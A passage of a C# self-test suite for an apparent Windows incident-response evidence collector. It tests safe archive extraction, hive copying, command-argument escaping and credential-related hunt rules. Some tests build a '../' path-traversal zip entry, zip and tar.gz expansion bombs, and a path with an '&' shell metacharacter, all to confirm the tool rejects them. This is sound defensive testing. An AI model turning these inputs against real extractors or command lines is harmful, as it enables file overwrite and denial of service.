            failed += RunOne("GuidedHuntPack_matches_rdp_and_admin_share_rules", GuidedHuntPack_matches_rdp_and_admin_share_rules, sb) ? 0 : 1;
            failed += RunOne("GuidedHuntPack_matches_task_service_and_credential_rules", GuidedHuntPack_matches_task_service_and_credential_rules, sb) ? 0 : 1;
            failed += RunOne("GuidedHuntPack_matches_cmdkey_and_klist_artifacts", GuidedHuntPack_matches_cmdkey_and_klist_artifacts, sb) ? 0 : 1;
            failed += RunOne("SummaryExport_serialize_includes_guided_hunt", SummaryExport_serialize_includes_guided_hunt, sb) ? 0 : 1;
            failed += RunOne("EndpointGovernance_empty_allowlist_blocks", EndpointGovernance_empty_allowlist_blocks, sb) ? 0 : 1;
            failed += RunOne("EndpointGovernance_prefix_allows_child_path", EndpointGovernance_prefix_allows_child_path, sb) ? 0 : 1;
            failed += RunOne("EndpointGovernance_different_host_rejected", EndpointGovernance_different_host_rejected, sb) ? 0 : 1;
            failed += RunOne("EndpointGovernance_path_case_mismatch_rejected", EndpointGovernance_path_case_mismatch_rejected, sb) ? 0 : 1;
            failed += RunOne("Security_ResolveSystemTool_absolute_under_system32", Security_ResolveSystemTool_absolute_under_system32, sb) ? 0 : 1;
            failed += RunOne("Security_ResolveSystemTool_rejects_unknown", Security_ResolveSystemTool_rejects_unknown, sb) ? 0 : 1;
            failed += RunOne("Security_DefaultDllImportSearchPaths_system32", Security_DefaultDllImportSearchPaths_system32, sb) ? 0 : 1;
            failed += RunOne("Security_EndpointGovernance_rejects_remote_http", Security_EndpointGovernance_rejects_remote_http, sb) ? 0 : 1;
            failed += RunOne("Security_EndpointGovernance_allows_loopback_http", Security_EndpointGovernance_allows_loopback_http, sb) ? 0 : 1;
            failed += RunOne("Security_OutboundTls_excludes_legacy", Security_OutboundTls_excludes_legacy, sb) ? 0 : 1;
            failed += RunOne("Security_OutboundTls_protocol_acceptance_predicate", Security_OutboundTls_protocol_acceptance_predicate, sb) ? 0 : 1;
            failed += RunOne("Security_RegistrySid_validator", Security_RegistrySid_validator, sb) ? 0 : 1;
            failed += RunOne("Security_EscapeArgForCmd_rejects_percent", Security_EscapeArgForCmd_rejects_percent, sb) ? 0 : 1;
            failed += RunOne("Security_QuoteProcessArgument_follows_argv_rules", Security_QuoteProcessArgument_follows_argv_rules, sb) ? 0 : 1;
            failed += RunOne("Security_Sqlite_version_floor", Security_Sqlite_version_floor, sb) ? 0 : 1;
            failed += RunOne("Security_Sqlite_signer_pin_matches_official_certs_only", Security_Sqlite_signer_pin_matches_official_certs_only, sb) ? 0 : 1;
            failed += RunOne("Security_Sqlite_interop_file_version_floor", Security_Sqlite_interop_file_version_floor, sb) ? 0 : 1;
            failed += RunOne("Security_Signature_revocation_unknown_is_not_revoked", Security_Signature_revocation_unknown_is_not_revoked, sb) ? 0 : 1;
            failed += RunOne("Security_Sqlite_interop_appearing_after_validation_is_detected", Security_Sqlite_interop_appearing_after_validation_is_detected, sb) ? 0 : 1;
            failed += RunOne("Security_ConfigSecret_dpapi_roundtrip_and_legacy", Security_ConfigSecret_dpapi_roundtrip_and_legacy, sb) ? 0 : 1;
            failed += RunOne("Security_ConfigSecret_legacy_plaintext_reported_not_migrated_on_load", Security_ConfigSecret_legacy_plaintext_reported_not_migrated_on_load, sb) ? 0 : 1;
            failed += RunOne("Security_BuildCmdExeWrappedCommandArguments", Security_BuildCmdExeWrappedCommandArguments, sb) ? 0 : 1;
            failed += RunOne("Security_Sqlite_preload_refusal_and_interop_path_gate", Security_Sqlite_preload_refusal_and_interop_path_gate, sb) ? 0 : 1;
            failed += RunOne("Security_EndpointGovernance_loopback_ip_parsing", Security_EndpointGovernance_loopback_ip_parsing, sb) ? 0 : 1;
            failed += RunOne("Security_RegistrySid_collection_inclusion_length_gate", Security_RegistrySid_collection_inclusion_length_gate, sb) ? 0 : 1;
            failed += RunOne("Security_ConfigSecret_preserve_ciphertext_on_unchanged_save", Security_ConfigSecret_preserve_ciphertext_on_unchanged_save, sb) ? 0 : 1;
            failed += RunOne("Security_ConfigSecret_clear_and_save_flows", Security_ConfigSecret_clear_and_save_flows, sb) ? 0 : 1;
            failed += RunOne("Security_MemoryHandoff_fully_qualified_paths", Security_MemoryHandoff_fully_qualified_paths, sb) ? 0 : 1;
            failed += RunOne("Security_ConfigManager_export_never_plaintext_secrets", Security_ConfigManager_export_never_plaintext_secrets, sb) ? 0 : 1;
            failed += RunOne("Security_ConfigManager_export_readonly_live_config", Security_ConfigManager_export_readonly_live_config, sb) ? 0 : 1;
            failed += RunOne("ConfigManager_collection_tuning_keys_have_defaults_and_normalize", ConfigManager_collection_tuning_keys_have_defaults_and_normalize, sb) ? 0 : 1;
            failed += RunOne("Logger_writes_operator_log_under_product_name", Logger_writes_operator_log_under_product_name, sb) ? 0 : 1;
            failed += RunOne("CollectionModeProfile_normalize_and_cases", CollectionModeProfile_normalize_and_cases, sb) ? 0 : 1;
            failed += RunOne("CollectionModeProfile_forensic_strict_blocks_outbound_helpers", CollectionModeProfile_forensic_strict_blocks_outbound_helpers, sb) ? 0 : 1;
            failed += RunOne("CollectionModeProfile_standard_allows_outbound_helpers", CollectionModeProfile_standard_allows_outbound_helpers, sb) ? 0 : 1;
            failed += RunOne("CollectionCoverage_report_includes_mode_profile", CollectionCoverage_report_includes_mode_profile, sb) ? 0 : 1;
            failed += RunOne("CollectionImpactPolicy_classifies_system_network_and_unknown_targets", CollectionImpactPolicy_classifies_system_network_and_unknown_targets, sb) ? 0 : 1;
            failed += RunOne("CollectionImpactPolicy_strict_restricts_enabled_high_impact_steps", CollectionImpactPolicy_strict_restricts_enabled_high_impact_steps, sb) ? 0 : 1;
            failed += RunOne("CollectionImpactPolicy_standard_does_not_restrict_steps", CollectionImpactPolicy_standard_does_not_restrict_steps, sb) ? 0 : 1;
            failed += RunOne("Collector_forensic_strict_without_acknowledgment_is_rejected_before_collection", Collector_forensic_strict_without_acknowledgment_is_rejected_before_collection, sb) ? 0 : 1;
            failed += RunOne("CollectionCoverage_forensic_policy_metadata_round_trips_and_marks_partial", CollectionCoverage_forensic_policy_metadata_round_trips_and_marks_partial, sb) ? 0 : 1;
            failed += RunOne("MemoryCollectors_run_policy_writes_skipped_sidecars_without_tools", MemoryCollectors_run_policy_writes_skipped_sidecars_without_tools, sb) ? 0 : 1;
            failed += RunOne("CollectionResult_profile_skip_sets_coverage_gap", CollectionResult_profile_skip_sets_coverage_gap, sb) ? 0 : 1;
            failed += RunOne("CollectionExitCode_distinguishes_errors_gaps_and_success", CollectionExitCode_distinguishes_errors_gaps_and_success, sb) ? 0 : 1;
            failed += RunOne("AnalysisClis_output_failure_returns_nonzero", AnalysisClis_output_failure_returns_nonzero, sb) ? 0 : 1;
            failed += RunOne("GraphCli_max_depth_rejects_non_positive_or_non_numeric", GraphCli_max_depth_rejects_non_positive_or_non_numeric, sb) ? 0 : 1;
            failed += RunOne("ZipUpload_gate_uses_run_profile_ForensicStrict_even_if_settings_Standard", ZipUpload_gate_uses_run_profile_ForensicStrict_even_if_settings_Standard, sb) ? 0 : 1;
            failed += RunOne("ZipUpload_gate_run_Standard_not_blocked_when_settings_ForensicStrict", ZipUpload_gate_run_Standard_not_blocked_when_settings_ForensicStrict, sb) ? 0 : 1;
            failed += RunOne("ZipUpload_gate_null_run_falls_back_to_settings_ForensicStrict", ZipUpload_gate_null_run_falls_back_to_settings_ForensicStrict, sb) ? 0 : 1;
            failed += RunOne("Dashboard_loaded_case_profiles_line_mixed", Dashboard_loaded_case_profiles_line_mixed, sb) ? 0 : 1;
            failed += RunOne("Dashboard_loaded_case_profiles_line_all_unlabeled", Dashboard_loaded_case_profiles_line_all_unlabeled, sb) ? 0 : 1;
            failed += RunOne("Dashboard_loaded_case_profiles_line_single", Dashboard_loaded_case_profiles_line_single, sb) ? 0 : 1;
            failed += RunOne("AiRedaction_basic_masks_collection_coverage_identity", AiRedaction_basic_masks_collection_coverage_identity, sb) ? 0 : 1;
            failed += RunOne("AiRedaction_basic_masks_memory_toolargs_paths", AiRedaction_basic_masks_memory_toolargs_paths, sb) ? 0 : 1;
            failed += RunOne("AiRedaction_basic_masks_top_level_host_case_id", AiRedaction_basic_masks_top_level_host_case_id, sb) ? 0 : 1;
            failed += RunOne("AiRedaction_basic_masks_memory_collector_user", AiRedaction_basic_masks_memory_collector_user, sb) ? 0 : 1;
            failed += RunOne("AiRedaction_basic_masks_fact_details_unc_paths_live_untouched", AiRedaction_basic_masks_fact_details_unc_paths_live_untouched, sb) ? 0 : 1;
            failed += RunOne("AiRedaction_basic_masks_workflow_notes_paths_live_untouched", AiRedaction_basic_masks_workflow_notes_paths_live_untouched, sb) ? 0 : 1;
            failed += RunOne("AiRedaction_basic_masks_fact_store_inputs_live_untouched", AiRedaction_basic_masks_fact_store_inputs_live_untouched, sb) ? 0 : 1;
            failed += RunOne("AiRedaction_strict_clears_fact_samples", AiRedaction_strict_clears_fact_samples, sb) ? 0 : 1;
            failed += RunOne("AiRedaction_basic_masks_ipv4_in_highlights", AiRedaction_basic_masks_ipv4_in_highlights, sb) ? 0 : 1;
            failed += RunOne("AiRedaction_none_unchanged_highlight", AiRedaction_none_unchanged_highlight, sb) ? 0 : 1;
            failed += RunOne("FixtureCorpus_committed_files_match_builder_and_parse_as_expected", FixtureCorpus_committed_files_match_builder_and_parse_as_expected, sb) ? 0 : 1;
            failed += RunOne("WindowsHost_TreeFullFallbacksAndHostileValues", WindowsHost_TreeFullFallbacksAndHostileValues, sb) ? 0 : 1;
            failed += RunOne("WindowsHost_MissingHivesAndCacheHit", WindowsHost_MissingHivesAndCacheHit, sb) ? 0 : 1;
            failed += RunOne("WindowsHost_LiveParsingAndPrecedence", WindowsHost_LiveParsingAndPrecedence, sb) ? 0 : 1;
            failed += RunOne("WindowsHost_CollectorFormattingAndSummaryJson", WindowsHost_CollectorFormattingAndSummaryJson, sb) ? 0 : 1;
            failed += RunOne("WindowsHost_R2_TreeRootIgnoredAndHostnameParsing", WindowsHost_R2_TreeRootIgnoredAndHostnameParsing, sb) ? 0 : 1;
            failed += RunOne("WindowsHost_R2_BasicAiRedactionAllTextFields", WindowsHost_R2_BasicAiRedactionAllTextFields, sb) ? 0 : 1;
            failed += RunOne("WindowsHost_R2_ValueShapesStrictDwordAndLiveNulCut", WindowsHost_R2_ValueShapesStrictDwordAndLiveNulCut, sb) ? 0 : 1;
            failed += RunOne("WindowsHost_R3_UncSpacesSelectCurrentUacHostname", WindowsHost_R3_UncSpacesSelectCurrentUacHostname, sb) ? 0 : 1;
            failed += RunOne("ArchiveLongPath_CompanionGroupAllRelocatedShareOneFolder", ArchiveLongPath_CompanionGroupAllRelocatedShareOneFolder, sb) ? 0 : 1;
            failed += RunOne("ArchiveLongPath_MixedFitAndTooLongRegroupsCompanionsAndKeepsOthers", ArchiveLongPath_MixedFitAndTooLongRegroupsCompanionsAndKeepsOthers, sb) ? 0 : 1;
            failed += RunOne("ArchiveLongPath_DirtyUsrClassHiveInTreeZipReplaysLogs", ArchiveLongPath_DirtyUsrClassHiveInTreeZipReplaysLogs, sb) ? 0 : 1;
            failed += RunOne("ArchiveLongPath_ReadRelocatedPathsAndNoIndexGuesses", ArchiveLongPath_ReadRelocatedPathsAndNoIndexGuesses, sb) ? 0 : 1;
            failed += RunOne("ArchiveLongPath_ReservedLongPathNamespaceBlocked", ArchiveLongPath_ReservedLongPathNamespaceBlocked, sb) ? 0 : 1;
            failed += RunOne("ArchiveLongPath_CaseCollisionAndFailedRegroupNoOverwrite", ArchiveLongPath_CaseCollisionAndFailedRegroupNoOverwrite, sb) ? 0 : 1;
            failed += RunOne("ArchiveLongPath_R3_FileNameBindingLegacyAndDotSlash", ArchiveLongPath_R3_FileNameBindingLegacyAndDotSlash, sb) ? 0 : 1;
            failed += RunOne("ArchiveLongPath_R3_CaseInsensitiveCompanionGroups", ArchiveLongPath_R3_CaseInsensitiveCompanionGroups, sb) ? 0 : 1;
            failed += RunOne("ArchiveLongPath_R3_WindowsContextForCompanions", ArchiveLongPath_R3_WindowsContextForCompanions, sb) ? 0 : 1;
            failed += RunOne("ArchiveLongPath_R3_WrapperOnlyLongPathReservation", ArchiveLongPath_R3_WrapperOnlyLongPathReservation, sb) ? 0 : 1;

            int cleanupFailures = CaseManager.CleanupAll();
            if (cleanupFailures > 0)
                sb.AppendLine("WARN: " + cleanupFailures.ToString(CultureInfo.InvariantCulture) +
                    " analysis workspace cleanup operation(s) failed.");

            sb.AppendLine();
            sb.AppendLine(failed == 0 ? "SUMMARY: 0 failed (all passed)." : "SUMMARY: " + failed + " failed.");

            string outPath = Path.Combine(Path.GetTempPath(), BuildInfo.SelfTestResultFileName);
            try
            {
                File.WriteAllText(outPath, sb.ToString(), new UTF8Encoding(false));
            }
            catch (Exception ex)
            {
                sb.AppendLine("WARN: could not write result file: " + ex.Message);
            }

            Console.Write(sb.ToString());
            return failed > 0 ? 1 : 0;
        }

        private static bool TestOfflineHiveCopy()
        {
            string dir = Path.Combine(Path.GetTempPath(), "hive_copy_test_" + Guid.NewGuid().ToString("N"));
            Directory.CreateDirectory(dir);
            var notes = new List<string>();
            IR_Collect.Utils.OfflineHiveCopy copy = null;
            try
            {
                string source = Path.Combine(dir, "SYSTEM");
                string[] suffixes = { "", ".log", ".log1", ".LOG2", ".regtrans-ms", ".blf", ".idx" };
                foreach (string suffix in suffixes) File.WriteAllBytes(source + suffix, new byte[] { 1, 2, 3 });
                DateTime stamp = File.GetLastWriteTimeUtc(source);
                DateTime created = File.GetCreationTimeUtc(source);
                copy = IR_Collect.Utils.OfflineHiveCopy.Create(source, notes);
                if (copy == null || Directory.GetFiles(copy.DirectoryPath).Length != 4 || notes.Count != 1) return false;
                foreach (string suffix in new[] { "", ".LOG", ".LOG1", ".LOG2" })
                    if (!File.ReadAllBytes(copy.HivePath + suffix).SequenceEqual(new byte[] { 1, 2, 3 })) return false;
                foreach (string suffix in suffixes)
                    if (!File.ReadAllBytes(source + suffix).SequenceEqual(new byte[] { 1, 2, 3 })) return false;
                if (File.GetLastWriteTimeUtc(source) != stamp || File.GetCreationTimeUtc(source) != created) return false;
                string temp = copy.DirectoryPath;
                copy.Cleanup(false, notes);
                copy = null;
                if (Directory.Exists(temp)) return false;
                if (IR_Collect.Utils.OfflineHiveCopy.Create(source + ".", notes) != null || !notes.Contains("Hive not read: unsafe name")) return false;
                if (IR_Collect.Utils.OfflineHiveCopy.Create(source + " ", notes) != null) return false;
                if (IR_Collect.Collectors.SystemCollector.ClassifyModulePath(@"C:\linked\SYSTEM", r => DriveType.Fixed, r => @"\Device\Mup\server\share") != IR_Collect.Collectors.SystemCollector.ModulePathClass.Remote) return false;
                if (IR_Collect.Collectors.SystemCollector.ModuleOpenStatus(0xC000050B) != "Redirected-NotRead") return false;
                string diagnostic = IR_Collect.Utils.OfflineHiveCopy.UnloadFailureNote("test-mount", "test-folder", "test-error");
                if (!diagnostic.Contains("test-mount") || !diagnostic.Contains("test-folder") || !diagnostic.Contains("test-error")) return false;
                foreach (string suffix in suffixes) if (suffix != "") File.Delete(source + suffix);
                copy = IR_Collect.Utils.OfflineHiveCopy.Create(source, notes);
                if (copy == null) return false;
                copy.Cleanup(false, notes); copy = null;
                File.WriteAllBytes(source + ".LOG1", new byte[] { 4, 5, 6 });
                // A sharing-denied sidecar must not suppress the readable hive.
                notes.Clear();
                using (var lockedLog = new FileStream(source + ".LOG1", FileMode.Open, FileAccess.ReadWrite, FileShare.None))
                {
                    copy = IR_Collect.Utils.OfflineHiveCopy.Create(source, notes);
                    if (copy == null || !File.ReadAllBytes(copy.HivePath).SequenceEqual(new byte[] { 1, 2, 3 }) ||
                        File.Exists(copy.HivePath + ".LOG1") || !notes.Contains("Hive log skipped: Unreadable SYSTEM.LOG1")) return false;
                    copy.Cleanup(false, notes); copy = null;
                }
                // An over-budget log is skipped with a note; the hive is still copied, without a partial log.
                copy = IR_Collect.Utils.OfflineHiveCopy.Create(source, notes, 5);
                if (copy == null || File.Exists(copy.HivePath + ".LOG1") || !notes.Contains("Hive log skipped: over copy size limit SYSTEM.LOG1")) return false;
                copy.Cleanup(false, notes); copy = null;
                // An over-budget hive is refused; a missing hive is reported as Missing, not Unreadable.
                if (IR_Collect.Utils.OfflineHiveCopy.Create(source, notes, 2) != null || !notes.Any(n => n.Contains("total copy size limit"))) return false;
                return IR_Collect.Utils.OfflineHiveCopy.Create(Path.Combine(dir, "Amcache.hve"), notes) == null && notes.Contains("Hive not read: Missing Amcache.hve");
            }
            finally
            {
                if (copy != null) copy.Cleanup(false, notes);
                try { Directory.Delete(dir, true); } catch { }
            }
        }

        private static bool RunOne(string name, Func<bool> test, StringBuilder sb)
        {
            var sw = System.Diagnostics.Stopwatch.StartNew();
            try
            {
                if (test())
                {
                    sb.AppendLine("PASS: " + name + (sw.ElapsedMilliseconds >= 5000 ? " (slow: " + (sw.ElapsedMilliseconds / 1000).ToString(CultureInfo.InvariantCulture) + " s)" : ""));
                    return true;
                }
                sb.AppendLine("FAIL: " + name + " (returned false)");
                return false;
            }
            catch (Exception ex)
            {
                sb.AppendLine("FAIL: " + name + " — " + ex.Message);
                return false;
            }
        }

        private static bool RunOne(string name, Func<StringBuilder, bool> test, StringBuilder sb)
        {
            var sw = System.Diagnostics.Stopwatch.StartNew();
            try
            {
                if (test(sb))
                {
                    sb.AppendLine("PASS: " + name + (sw.ElapsedMilliseconds >= 5000 ? " (slow: " + (sw.ElapsedMilliseconds / 1000).ToString(CultureInfo.InvariantCulture) + " s)" : ""));
                    return true;
                }
                sb.AppendLine("FAIL: " + name + " (returned false)");
                return false;
            }
            catch (Exception ex)
            {
                sb.AppendLine("FAIL: " + name + " — " + ex.Message);
                return false;
            }
        }

        private static bool LogFailCheck(StringBuilder log, string checkName, string detail = null)
        {
            if (log != null)
                log.AppendLine("  FAIL CHECK: " + checkName + (string.IsNullOrEmpty(detail) ? "" : " - " + detail));
            return false;
        }

        private static bool IsPathUnderRoot_accepts_child()
        {
            string root = Path.Combine(Path.GetTempPath(), "IRCollectPathTest_" + Guid.NewGuid().ToString("N"));
            try
            {
                string child = Path.Combine(root, "sub", "f.txt");
                Directory.CreateDirectory(Path.GetDirectoryName(child));
                File.WriteAllText(child, "x");
                return CaseManager.IsPathUnderRoot(child, root);
            }
            finally
            {
                TryDeleteDir(root);
            }
        }

        private static bool IsPathUnderRoot_rejects_prefix_sibling()
        {
            string root = Path.Combine(Path.GetTempPath(), "IRCollectPathTestA_" + Guid.NewGuid().ToString("N"));
            string sibling = root + "_X";
            try
            {
                Directory.CreateDirectory(root);
                Directory.CreateDirectory(sibling);
                string file = Path.Combine(sibling, "f.txt");
                File.WriteAllText(file, "x");
                return !CaseManager.IsPathUnderRoot(file, root);
            }
            finally
            {
                TryDeleteDir(root);
                TryDeleteDir(sibling);
            }
        }

        private static bool ExtractZip_rejects_traversal_only()
        {
            string dir = Path.Combine(Path.GetTempPath(), "IRCollectZipT_" + Guid.NewGuid().ToString("N"));
            Directory.CreateDirectory(dir);
            string zipPath = Path.Combine(dir, "t.zip");
            string extractDir = Path.Combine(dir, "out");
            try
            {
                Directory.CreateDirectory(extractDir);
                using (var fs = new FileStream(zipPath, FileMode.Create))
                using (var archive = new ZipArchive(fs, ZipArchiveMode.Create))
                {
                    string entryName = ".." + Path.AltDirectorySeparatorChar + "outside.txt";
                    ZipArchiveEntry e = archive.CreateEntry(entryName, CompressionLevel.Fastest);
                    using (var w = new StreamWriter(e.Open()))
                        w.Write("bad");
                }
                try
                {
                    CaseManager.ExtractZipSafely(zipPath, extractDir);
                    return false;
                }
                catch (InvalidDataException)
                {
                    return true;
                }
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool ExtractZip_accepts_plain_entry()
        {
            string dir = Path.Combine(Path.GetTempPath(), "IRCollectZipG_" + Guid.NewGuid().ToString("N"));
            Directory.CreateDirectory(dir);
            string zipPath = Path.Combine(dir, "t.zip");
            string extractDir = Path.Combine(dir, "out");
            try
            {
                Directory.CreateDirectory(extractDir);
                using (var fs = new FileStream(zipPath, FileMode.Create))
                using (var archive = new ZipArchive(fs, ZipArchiveMode.Create))
                {
                    ZipArchiveEntry e = archive.CreateEntry("ok.txt", CompressionLevel.Fastest);
                    using (var w = new StreamWriter(e.Open()))
                        w.Write("ok");
                }
                CaseManager.ExtractZipSafely(zipPath, extractDir);
                return File.Exists(Path.Combine(extractDir, "ok.txt"));
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool ArchiveIntake_zip_maps_windows_invalid_name()
        {
            string dir = Path.Combine(Path.GetTempPath(), "IRCollectZipMap_" + Guid.NewGuid().ToString("N"));
            string zipPath = Path.Combine(dir, "uac.zip");
            string extractDir = Path.Combine(dir, "out");
            try
            {
                Directory.CreateDirectory(dir);
                using (var fs = new FileStream(zipPath, FileMode.Create))
                using (var archive = new ZipArchive(fs, ZipArchiveMode.Create))
                {
                    ZipArchiveEntry e = archive.CreateEntry("uac/[root]/tmp/name:stream.txt", CompressionLevel.Fastest);
                    using (var w = new StreamWriter(e.Open(), new UTF8Encoding(false)))
                        w.Write("evidence");
                }

                ArchiveExtractionResult result = ArchiveIntake.ExtractSafely(zipPath, extractDir);
                ArchiveEntryRecord record = result.Entries.FirstOrDefault(x =>
                    string.Equals(x.OriginalPath, "uac/[root]/tmp/name:stream.txt", StringComparison.Ordinal));
                if (record == null || string.Equals(record.OriginalPath, record.ExtractedPath, StringComparison.Ordinal)) return false;
                if (!string.Equals(record.Status, "renamed-for-windows", StringComparison.Ordinal)) return false;
                string extracted = Path.Combine(extractDir, record.ExtractedPath.Replace('/', Path.DirectorySeparatorChar));
                return File.Exists(extracted) &&
                    File.ReadAllText(extracted).IndexOf("evidence", StringComparison.Ordinal) >= 0 &&
                    File.Exists(Path.Combine(extractDir, ArtifactNames.UacArchiveEntriesCsv));
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool ArchiveIntake_tar_pax_preserves_unicode_path()
        {
            string dir = Path.Combine(Path.GetTempPath(), "IRCollectPax_" + Guid.NewGuid().ToString("N"));
            string archivePath = Path.Combine(dir, "pax.tar.gz");
            string extractDir = Path.Combine(dir, "out");
            const string unicodePath = "uac/[root]/home/analyst/\u8abf\u67e5\u8a18\u9304.txt";
            try
            {
                Directory.CreateDirectory(dir);
                using (FileStream file = new FileStream(archivePath, FileMode.Create, FileAccess.Write, FileShare.None))
                using (GZipStream gzip = new GZipStream(file, CompressionMode.Compress))
                {
                    WriteTarEntry(gzip, "PaxHeader", BuildPaxRecord("path", unicodePath), 'x');
                    WriteTarEntry(gzip, "placeholder.txt", Encoding.UTF8.GetBytes("unicode evidence"), '0');
                    gzip.Write(new byte[1024], 0, 1024);
                }

                ArchiveExtractionResult result = ArchiveIntake.ExtractSafely(archivePath, extractDir);
                ArchiveEntryRecord record = result.Entries.FirstOrDefault(x => string.Equals(x.OriginalPath, unicodePath, StringComparison.Ordinal));
                if (record == null) return false;
                string extracted = Path.Combine(extractDir, record.ExtractedPath.Replace('/', Path.DirectorySeparatorChar));
                return File.Exists(extracted) && File.ReadAllText(extracted).IndexOf("unicode evidence", StringComparison.Ordinal) >= 0;
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool ArchiveIntake_rejects_zip_expansion_bomb_without_partial_output()
        {
            string dir = Path.Combine(Path.GetTempPath(), "IRCollectZipBomb_" + Guid.NewGuid().ToString("N"));
            string archivePath = Path.Combine(dir, "bomb.zip");
            string extractDir = Path.Combine(dir, "out");
            try
            {
                Directory.CreateDirectory(dir);
                using (var fs = new FileStream(archivePath, FileMode.Create, FileAccess.Write, FileShare.None))
                using (var archive = new ZipArchive(fs, ZipArchiveMode.Create))
                {
                    ZipArchiveEntry entry = archive.CreateEntry("zeros.bin", CompressionLevel.Optimal);
                    using (Stream output = entry.Open())
                    {
                        byte[] zeros = new byte[1024 * 1024];
                        output.Write(zeros, 0, zeros.Length);
                    }
                }

                var options = CreateSmallArchiveSafetyOptions();
                options.ExpansionRatioMinimumBytes = 1;
                options.MaxExpansionRatio = 2.0;
                bool rejected = false;
                try { ArchiveIntake.ExtractSafely(archivePath, extractDir, options); }
                catch (InvalidDataException) { rejected = true; }
                return rejected && HasNoPublishedOrStagingOutput(dir, extractDir);
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool ArchiveIntake_rejects_targz_expansion_bomb_without_partial_output()
        {
            string dir = Path.Combine(Path.GetTempPath(), "IRCollectTarBomb_" + Guid.NewGuid().ToString("N"));
            string archivePath = Path.Combine(dir, "bomb.tar.gz");
            string extractDir = Path.Combine(dir, "out");
            try
            {
                Directory.CreateDirectory(dir);
                using (FileStream file = new FileStream(archivePath, FileMode.Create, FileAccess.Write, FileShare.None))
                using (GZipStream gzip = new GZipStream(file, CompressionMode.Compress))
                {
                    WriteTarEntry(gzip, "uac/[root]/tmp/zeros.bin", new byte[1024 * 1024], '0');
                    gzip.Write(new byte[1024], 0, 1024);
                }

                var options = CreateSmallArchiveSafetyOptions();
                options.ExpansionRatioMinimumBytes = 1;
                options.MaxExpansionRatio = 2.0;
                bool rejected = false;
                try { ArchiveIntake.ExtractSafely(archivePath, extractDir, options); }
                catch (InvalidDataException) { rejected = true; }
                return rejected && HasNoPublishedOrStagingOutput(dir, extractDir);
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool ArchiveIntake_rejects_low_disk_without_partial_output()
        {
            string dir = Path.Combine(Path.GetTempPath(), "IRCollectLowDisk_" + Guid.NewGuid().ToString("N"));
            string archivePath = Path.Combine(dir, "evidence.zip");
            string extractDir = Path.Combine(dir, "out");
            try
            {
                Directory.CreateDirectory(dir);
                using (var fs = new FileStream(archivePath, FileMode.Create, FileAccess.Write, FileShare.None))
                using (var archive = new ZipArchive(fs, ZipArchiveMode.Create))
                {
                    ZipArchiveEntry entry = archive.CreateEntry("evidence.bin", CompressionLevel.NoCompression);
                    using (Stream output = entry.Open())
                    {
                        byte[] bytes = new byte[4096];
                        for (int i = 0; i < bytes.Length; i++) bytes[i] = (byte)(i % 251);
                        output.Write(bytes, 0, bytes.Length);
                    }
                }

                var options = CreateSmallArchiveSafetyOptions();
                options.AvailableFreeSpaceBytesOverride = 4096;
                options.MinimumFreeSpaceBytes = 1024;
                bool rejected = false;
                try { ArchiveIntake.ExtractSafely(archivePath, extractDir, options); }
                catch (IOException) { rejected = true; }
                return rejected && HasNoPublishedOrStagingOutput(dir, extractDir);
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool ArchiveIntake_cancellation_leaves_no_partial_output()
        {
            string dir = Path.Combine(Path.GetTempPath(), "IRCollectCancel_" + Guid.NewGuid().ToString("N"));
            string archivePath = Path.Combine(dir, "evidence.zip");
            string extractDir = Path.Combine(dir, "out");
            try
            {
                Directory.CreateDirectory(dir);
                using (var fs = new FileStream(archivePath, FileMode.Create, FileAccess.Write, FileShare.None))
                using (var archive = new ZipArchive(fs, ZipArchiveMode.Create))
                {
                    ZipArchiveEntry entry = archive.CreateEntry("evidence.txt", CompressionLevel.Fastest);
                    using (var writer = new StreamWriter(entry.Open(), new UTF8Encoding(false)))
                        writer.Write("cancelled evidence");
                }

                var cancellation = new CancellationTokenSource();
                cancellation.Cancel();
                bool cancelled = false;
                try { ArchiveIntake.ExtractSafely(archivePath, extractDir, cancellation.Token); }
                catch (OperationCanceledException) { cancelled = true; }
                finally { cancellation.Dispose(); }
                return cancelled && HasNoPublishedOrStagingOutput(dir, extractDir);
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static ArchiveIntakeOptions CreateSmallArchiveSafetyOptions()
        {
            return new ArchiveIntakeOptions
            {
                MaxArchiveEntries = 100,
                MaxExtractedBytes = 4L * 1024 * 1024,
                MaxSingleEntryBytes = 2L * 1024 * 1024,
                ExpansionRatioMinimumBytes = 1024 * 1024,
                MaxExpansionRatio = 1000.0,
                MinimumFreeSpaceBytes = 0,
                AvailableFreeSpaceBytesOverride = 16L * 1024 * 1024
            };
        }

        private static bool HasNoPublishedOrStagingOutput(string parent, string destination)
        {
            if (Directory.Exists(destination) || File.Exists(destination)) return false;
            string name = Path.GetFileName(destination);
            return Directory.GetDirectories(parent, name + ".partial-*", SearchOption.TopDirectoryOnly).Length == 0;
        }

        private static bool Cli_unknown_arg_exits_nonzero()
        {
            string exe = Assembly.GetExecutingAssembly().Location;
            if (string.IsNullOrEmpty(exe) || !File.Exists(exe))
                return false;

            var psi = new ProcessStartInfo
            {
                FileName = exe,
                Arguments = "--IRCollectNonexistentFlag987",
                UseShellExecute = false,
                CreateNoWindow = true,
                RedirectStandardOutput = true,
                RedirectStandardError = true
            };
            using (Process p = Process.Start(psi))
            {
                if (p == null) return false;
                if (!p.WaitForExit(120000))
                {
                    try { p.Kill(); } catch { }
                    return false;
                }
                return p.ExitCode == 1;
            }
        }

        private static bool EscapeArgForCmd_quotes_metachars_without_caret_corruption()
        {
            // '&' must be preserved verbatim inside quotes (the old code injected a stray '^').
            string amp = Collector.CommandHelper.EscapeArgForCmd(@"C:\out\a&b\reg.hiv");
            if (amp != "\"C:\\out\\a&b\\reg.hiv\"") return false;
            // A path with a space is quoted.
            string sp = Collector.CommandHelper.EscapeArgForCmd(@"C:\Program Files\x.reg");
            if (sp != "\"C:\\Program Files\\x.reg\"") return false;
            // A plain path with no metachars is returned unquoted, unchanged.
            string plain = Collector.CommandHelper.EscapeArgForCmd(@"C:\out\reg.hiv");
            if (plain != @"C:\out\reg.hiv") return false;
            // A stray double-quote (illegal in real paths) is stripped so it cannot break out of quoting.
            string q = Collector.CommandHelper.EscapeArgForCmd("a\"b c");
            if (q.IndexOf('"') != 0 || q[q.Length - 1] != '"') return false; // wrapped
